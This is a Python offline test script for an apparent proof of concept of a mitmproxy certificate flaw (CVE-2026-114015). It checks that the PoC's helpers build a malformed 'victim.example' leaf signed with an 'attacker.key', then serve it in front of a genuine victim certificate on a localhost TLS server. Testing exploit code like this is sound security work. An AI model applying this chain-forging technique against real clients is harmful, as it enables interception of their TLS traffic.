#!/usr/bin/env python3
"""Offline unit test for CVE-2026-114015 mitmproxy cert helpers.

Uses only the Python standard library + the openssl CLI. It never touches the
network and does not modify files in the parent PoC's certs/ directory.
Run from the mitmproxy-cve checkout:

    python3 test_cve_2026_114015_offline.py
"""

from __future__ import annotations

import importlib.util
import re
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
from pathlib import Path

HERE = Path(__file__).resolve().parent
PARENT = HERE.parent
CERTS = PARENT / "certs"


def load_core():
    spec = importlib.util.spec_from_file_location(
        "cve_2026_114015_cert", HERE / "mitmproxy/addons/cve_2026_114015_cert.py"
    )
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def fingerprint(pem_path: Path) -> str:
    out = subprocess.run(
        ["openssl", "x509", "-in", str(pem_path), "-noout", "-fingerprint", "-sha256"],
        check=True,
        capture_output=True,
        text=True,
    ).stdout.strip()
    return out.split("=", 1)[1]


def fingerprint_pem(pem_text: str) -> str:
    out = subprocess.run(
        ["openssl", "x509", "-noout", "-fingerprint", "-sha256"],
        input=pem_text.encode("ascii"),
        check=True,
        capture_output=True,
    ).stdout.decode().strip()
    return out.split("=", 1)[1]


class TlsServer:
    """Short-lived local TLS server for offline chain tests."""

    def __init__(self, cert: Path, key: Path):
        self.ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        self.ctx.load_cert_chain(str(cert), str(key))
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("127.0.0.1", 0))
        self.sock.listen(16)
        self.port = self.sock.getsockname()[1]
        self.stop = threading.Event()
        self.thread = threading.Thread(target=self._serve, daemon=True)
        self.thread.start()

    def _serve(self):
        self.sock.settimeout(0.2)
        while not self.stop.is_set():
            try:
                conn, _ = self.sock.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            threading.Thread(target=self._handle, args=(conn,), daemon=True).start()

    def _handle(self, conn: socket.socket):
        try:
            tls = self.ctx.wrap_socket(conn, server_side=True)
            try:
                tls.recv(4096)
            except OSError:
                pass
            tls.close()
        except Exception:
            try:
                conn.close()
            except OSError:
                pass

    def close(self):
        self.stop.set()
        try:
            self.sock.close()
        except OSError:
            pass
        self.thread.join(2)


def main() -> int:
    core = load_core()
    assert core.sslip_host_for_ip("203.0.113.5") == "203-0-113-5.sslip.io"
    assert core.sslip_host_for_ip("127.0.0.1") == "127-0-0-1.sslip.io"
    try:
        core.sslip_host_for_ip("2001:db8::1")
    except ValueError:
        pass
    else:
        raise AssertionError("expected IPv6 sslip.io derivation to raise ValueError")

    for f in (
        CERTS / "attacker.key",
        CERTS / "intermediate.pem",
        CERTS / "intermediate.key",
        CERTS / "victim_leaf.pem",
        CERTS / "victim.key",
    ):
        assert f.is_file(), f"missing required cert file: {f}"

    parent_before = {p.name: (p.stat().st_size, p.stat().st_mtime_ns) for p in CERTS.iterdir()}

    with tempfile.TemporaryDirectory(prefix="cve114015-offline-") as td:
        td = Path(td)
        cache = td / "cache"
        leaf = core.generate_malformed_leaf(
            "victim.example",
            CERTS / "attacker.key",
            CERTS / "intermediate.pem",
            CERTS / "intermediate.key",
            cache,
        )
        assert leaf.is_file()
        info = subprocess.run(
            ["openssl", "x509", "-in", str(leaf), "-noout", "-subject", "-dates"],
            capture_output=True,
            text=True,
            check=True,
        ).stdout
        assert "CN=victim.example" in info, info
        assert "Bad time value" in info, info
        print("[ok] generated malformed leaf:", leaf.relative_to(td))

        # Start a local "genuine victim" TLS server and fetch its chain.
        victim = TlsServer(CERTS / "victim_leaf.pem", CERTS / "victim.key")
        try:
            genuine = core.fetch_genuine_chain(
                "victim.example", connect_ip="127.0.0.1", port=victim.port
            )
        finally:
            victim.close()
        assert genuine.count("BEGIN CERTIFICATE") >= 1
        assert fingerprint_pem(genuine) == fingerprint(CERTS / "victim_leaf.pem")
        print("[ok] fetched genuine chain from local TLS server")

        chain_file = core.assemble_chain_file(leaf, genuine, td / "server_chain.pem")
        assert chain_file.read_text().count("BEGIN CERTIFICATE") == 2

        # Serve [malformed leaf] + [genuine chain] with attacker.key and check
        # what a client sees on the wire.
        malicious = TlsServer(chain_file, CERTS / "attacker.key")
        try:
            out = subprocess.run(
                [
                    "openssl",
                    "s_client",
                    "-connect",
                    f"127.0.0.1:{malicious.port}",
                    "-servername",
                    "victim.example",
                    "-showcerts",
                ],
                input=b"",
                capture_output=True,
                timeout=15,
            )
        finally:
            malicious.close()
        text = out.stdout.decode("latin1", "replace")
        assert out.returncode == 0, out.stderr.decode("latin1", "replace")
        blocks = re.findall(
            r"-----BEGIN CERTIFICATE-----.*?-----END CERTIFICATE-----", text, re.DOTALL
        )
        assert len(blocks) == 2, f"expected 2 certs on wire, got {len(blocks)}"
        first_info = subprocess.run(
            ["openssl", "x509", "-noout", "-subject", "-dates"],
            input=blocks[0].encode("ascii"),
            capture_output=True,
            check=True,
        ).stdout.decode("utf-8", "replace")
        assert "Bad time value" in first_info, first_info
        assert fingerprint_pem(blocks[1]) == fingerprint(CERTS / "victim_leaf.pem")
        print("[ok] wire chain is [malformed leaf, genuine victim leaf]")

    parent_after = {p.name: (p.stat().st_size, p.stat().st_mtime_ns) for p in CERTS.iterdir()}
    assert parent_before == parent_after, "parent PoC certs directory was modified!"
    print("[ok] parent certs/ directory untouched")
    print("OFFLINE TESTS PASSED")
    return 0


if __name__ == "__main__":
    sys.exit(main())
